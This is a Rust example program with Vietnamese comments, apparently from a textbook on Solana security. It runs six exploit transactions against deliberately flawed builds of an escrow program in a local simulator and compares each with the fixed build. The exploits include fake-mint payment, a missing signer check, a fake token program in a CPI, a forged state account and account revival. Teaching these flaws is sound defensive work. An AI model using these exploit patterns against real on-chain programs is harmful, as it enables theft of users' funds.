//! Tấn công chương trình ký quỹ: với mỗi biến thể lỗi (một ELF riêng dựng bằng cờ tính năng
//! cargo), dựng giao dịch khai thác và cho chạy trên BẢN LỖI (in thiệt hại) và BẢN ĐÚNG (in mã
//! lỗi bị chặn). Dùng: cargo run --example tan_cong
//! ELF lấy từ $SOLANA_TOOLS/target-sbf/ch12/ (do chay.sh dựng). Token: p-token mạng chính.
use {
    solana_account::{Account, AccountSharedData, ReadableAccount},
    solana_instruction::Instruction,
    solana_pubkey::Pubkey,
    svm_thu::KetQua,
    token_thu::{kich_ban::{meta, Van}, *},
};

fn main() {
    let token = elf::p_token();
    let dung = elf::cua_sach("ky_quy.so");
    println!("# Tan cong chuong trinh ky quy tren SVM cua Agave v4.5.0 voi p-token mang chinh");
    println!("# Vi du thu nho: nguoi ban khoa 100 X, gia 30 Y. Moi bien the loi la mot ELF dung bang co cargo.\n");
    quan_he(&dung, &elf::cua_sach("ky_quy-bo_quan_he.so"), &token);
    chu_ky(&dung, &elf::cua_sach("ky_quy-bo_chu_ky.so"), &token);
    bump(&dung, &elf::cua_sach("ky_quy-bo_bump.so"), &token);
    cpi(&dung, &elf::cua_sach("ky_quy-bo_cpi.so"), &token);
    owner(&dung, &elf::cua_sach("ky_quy-bo_owner.so"), &token);
    xoa(&dung, &elf::cua_sach("ky_quy-bo_xoa.so"), &token);
}

fn ml(kq: &KetQua) -> String { ket_cuc(kq) }

// (vi) bo_quan_he — bien the quan trong nhat: nguoi mua "tra" bang mint Z vo gia tri tu tao.
fn quan_he(dung: &[u8], loi: &[u8], token: &[u8]) {
    println!("== (vi) bo_quan_he: bo kiem quan he mint/chu cua seller_y va kho (ma loi dung: Custom(10))");
    println!("   Khai thac: nguoi mua tu tao mint Z vo gia tri, dung mot tai khoan Z cua minh lam seller_y.");
    for (ten, elf) in [("BAN LOI ", loi), ("BAN DUNG", dung)] {
        let v = Van::moi(elf, token);
        let mint_z = lap(0x5A);
        let buyer_z = lap(0x5B);       // nguon "tra" cua nguoi mua
        let gia_seller_y = lap(0x5C);  // tai khoan Z cua nguoi mua, dong vai seller_y
        v.tao_mint(mint_z, &v.buyer.pubkey());
        v.tao_tk(buyer_z, mint_z, &v.buyer.pubkey());
        v.tao_tk(gia_seller_y, mint_z, &v.buyer.pubkey());
        v.duc(mint_z, buyer_z, 30, &v.buyer);
        let truoc = (v.so_du(&v.buyer_x), v.so_du(&v.seller_y), v.so_du(&buyer_z));
        // nhan voi buyer_y = buyer_z (mint Z), seller_y = tai khoan Z cua nguoi mua.
        let mut ix = v.lenh_nhan();
        ix.accounts[4].pubkey = buyer_z;       // buyer_y -> buyer_z
        ix.accounts[5].pubkey = gia_seller_y;  // seller_y -> tai khoan Z cua nguoi mua
        let kq = v.chay(&[ix], &[&v.buyer]);
        let sau = (v.so_du(&v.buyer_x), v.so_du(&v.seller_y), v.so_du(&buyer_z));
        println!("  [{ten}] ket qua = {}", ml(&kq));
        println!("          buyer_x(X): {}->{} ; seller_y(Y that): {}->{} ; buyer_z(Z): {}->{}",
            truoc.0, sau.0, truoc.1, sau.1, truoc.2, sau.2);
        if kq.trang_thai.is_ok() {
            println!("          => KHAI THAC THANH CONG: nguoi mua nhan {} X, nguoi ban nhan 0 Y (chi mat 30 Z vo gia tri).", sau.0 - truoc.0);
        }
    }
    println!();
}

// (ii) bo_chu_ky — ke gian goi huy khong can chu ky nguoi ban, rut X ve tai khoan cua minh.
fn chu_ky(dung: &[u8], loi: &[u8], token: &[u8]) {
    println!("== (ii) bo_chu_ky: bo kiem chu ky nguoi ban o lenh huy (ma loi dung: Custom(1))");
    println!("   Khai thac: ke gian goi huy, seller_x = tai khoan X cua minh, nguoi ban KHONG ky.");
    for (ten, elf) in [("BAN LOI ", loi), ("BAN DUNG", dung)] {
        let v = Van::moi(elf, token);
        let attacker_x = lap(0x6A); // tai khoan X cua ke gian (chu token = nguoi mua)
        v.tao_tk(attacker_x, v.mint_x, &v.buyer.pubkey());
        let truoc = v.so_du(&attacker_x);
        let mut ix = v.lenh_huy();
        ix.accounts[3].is_signer = false;    // nguoi ban KHONG ky
        ix.accounts[4].pubkey = attacker_x;  // seller_x -> tai khoan cua ke gian
        let kq = v.chay(&[ix], &[]); // chi payer ky
        let sau = v.so_du(&attacker_x);
        println!("  [{ten}] ket qua = {} ; attacker_x(X): {}->{}", ml(&kq), truoc, sau);
        if kq.trang_thai.is_ok() {
            println!("          => KHAI THAC THANH CONG: ke gian rut {} X ma khong co chu ky nguoi ban.", sau - truoc);
        }
    }
    println!();
}

// (iii) bo_bump — nhan bump tu du lieu lenh. Minh hoa cong kiem.
fn bump(dung: &[u8], loi: &[u8], token: &[u8]) {
    println!("== (iii) bo_bump: nhan bump tu du lieu lenh thay cho bump chuan (ma loi dung: Custom(6))");
    for (ten, elf) in [("BAN LOI ", loi), ("BAN DUNG", dung)] {
        let v = Van::moi(elf, token);
        let bump_khac = (0..v.bump).rev().find(|b| {
            Pubkey::create_program_address(&[b"authority", v.state.pubkey().as_ref(), &[*b]], &v.escrow).is_ok()
        }).unwrap();
        let auth_khac = Pubkey::create_program_address(&[b"authority", v.state.pubkey().as_ref(), &[bump_khac]], &v.escrow).unwrap();
        let mut ix = v.lenh_huy();
        ix.data = vec![2u8, bump_khac]; // huy, kem bump phi chuan o cuoi
        ix.accounts[2].pubkey = auth_khac;
        let kq = v.chay(&[ix], &[&v.seller]);
        println!("  [{ten}] bump chuan={} bump phi chuan={} -> {}", v.bump, bump_khac, ml(&kq));
    }
    println!("   (ghi chu: ban dung chan bang Custom(6). Ban loi nhan PDA phi chuan nhung kho do PDA CHUAN");
    println!("    lam chu, nen CPI Transfer tu kho van that bai o tang p-token (OwnerMismatch). Khai thac tron");
    println!("    ven can ke gian dat san kho duoi PDA phi chuan — khong dung duoc trong mot van tu chua.)\n");
}

// (iv) bo_cpi — bo kiem chuong trinh dich cua CPI; goi chuong trinh token gia.
fn cpi(dung: &[u8], loi: &[u8], token: &[u8]) {
    println!("== (iv) bo_cpi: bo kiem chuong trinh dich cua CPI (ma loi dung: Custom(7))");
    println!("   Khai thac: truyen chuong trinh 'token gia' (tra 0 cho moi lenh) thay cho Tokenkeg.");
    let token_gia_id = lap(0x6F);
    let elf_gia = elf::cua_sach("token_gia.so");
    for (ten, elf) in [("BAN LOI ", loi), ("BAN DUNG", dung)] {
        let v = Van::moi(elf, token);
        v.mt.trien_khai(token_gia_id, &elf_gia);
        let truoc = v.so_du(&v.seller_x);
        let mut ix = v.lenh_huy();
        ix.accounts[5].pubkey = token_gia_id; // token -> token gia
        let kq = v.chay(&[ix], &[&v.seller]);
        let sau = v.so_du(&v.seller_x);
        let kho_con = v.mt.tai_khoan(&v.vault.pubkey()).map(|t| TaiKhoanToken(t.data()).amount()).unwrap_or(0);
        println!("  [{ten}] token gia -> {} ; seller_x(X): {}->{} ; kho con: {} X", ml(&kq), truoc, sau, kho_con);
        if kq.trang_thai.is_ok() {
            println!("          => Chuong trinh \"thanh cong\" nhung token gia khong chuyen gi: kho VAN giu {} X,", kho_con);
            println!("             trang thai van bi dong. Day la dau hieu CPI ton thuong: lenh bao thanh cong ma khong co hieu luc that.");
        }
    }
    println!();
}

// (i) bo_owner — bo kiem chu so huu tai khoan trang thai; nhoi trang thai gia.
fn owner(dung: &[u8], loi: &[u8], token: &[u8]) {
    println!("== (i) bo_owner: bo kiem chu so huu tai khoan trang thai (ma loi dung: Custom(2))");
    println!("   Khai thac: ke gian nhoi mot 'trang thai' gia do System so huu (khong phai ky quy).");
    for (ten, elf) in [("BAN LOI ", loi), ("BAN DUNG", dung)] {
        let v = Van::moi(elf, token);
        let gia_state = lap(0x7A);
        let (auth_gia, bump_gia) = Pubkey::find_program_address(&[b"authority", gia_state.as_ref()], &v.escrow);
        let mut d = vec![0u8; 114];
        d[0] = 1; d[1] = bump_gia;
        d[2..34].copy_from_slice(v.seller.pubkey().as_ref());
        d[34..66].copy_from_slice(v.mint_x.as_ref());
        d[66..98].copy_from_slice(v.mint_y.as_ref());
        d[98..106].copy_from_slice(&30u64.to_le_bytes());
        d[106..114].copy_from_slice(&100u64.to_le_bytes());
        v.mt.dat_tai_khoan(gia_state, AccountSharedData::from(Account {
            lamports: v.mt.rent.minimum_balance(114), data: d,
            owner: solana_sdk_ids::system_program::id(), executable: false, rent_epoch: u64::MAX,
        }));
        let mut ix = v.lenh_huy();
        ix.accounts[0].pubkey = gia_state;
        ix.accounts[2].pubkey = auth_gia;
        let kq = v.chay(&[ix], &[&v.seller]);
        println!("  [{ten}] trang thai gia do System so huu -> {}", ml(&kq));
    }
    println!("   (ghi chu: ban dung chan bang Custom(2). Ban loi vuot kiem chu so huu nhung kho that do PDA cua");
    println!("    TRANG THAI THAT lam chu, nen PDA cua trang thai gia khong ky duoc lenh rut kho. Khai thac tron ven");
    println!("    can ke gian dung san kho duoi PDA cua trang thai gia — minh hoa dung o cong kiem chu so huu.)\n");
}

// (v) bo_xoa — dong tai khoan khong xoa du lieu (hoi sinh). Quan sat qua du lieu con lai.
fn xoa(dung: &[u8], loi: &[u8], token: &[u8]) {
    use token_thu::Signer;
    println!("== (v) bo_xoa: dong tai khoan trang thai nhung khong xoa du lieu (hoi sinh)");
    println!("   svm-thu xoa tai khoan 0 lamport; de quan sat, cung giao dich nap lai state 1 trieu lamport.");
    for (ten, elf) in [("BAN LOI ", loi), ("BAN DUNG", dung)] {
        let v = Van::moi(elf, token);
        let huy = v.lenh_huy();
        let nap_lai = solana_system_interface::instruction::transfer(&v.payer.pubkey(), &v.state.pubkey(), 1_000_000);
        let kq = v.chay(&[huy, nap_lai], &[&v.seller]);
        let con = v.mt.tai_khoan(&v.state.pubkey());
        let (init, dai) = con.as_ref().map(|t| (t.data().first().copied().unwrap_or(0), t.data().len())).unwrap_or((255, 0));
        println!("  [{ten}] huy + nap lai -> {} ; state con={} init_byte={} dai={}", ml(&kq), con.is_some(), init, dai);
        if init == 1 {
            println!("          => du lieu ky quy (init=1) CON NGUYEN sau khi dong: tai khoan bi hoi sinh voi trang thai cu.");
        } else if con.is_some() {
            println!("          => du lieu da bi xoa (init=0): du duoc nap lai lamport, khong con la ky quy hop le.");
        }
    }
    println!();
}
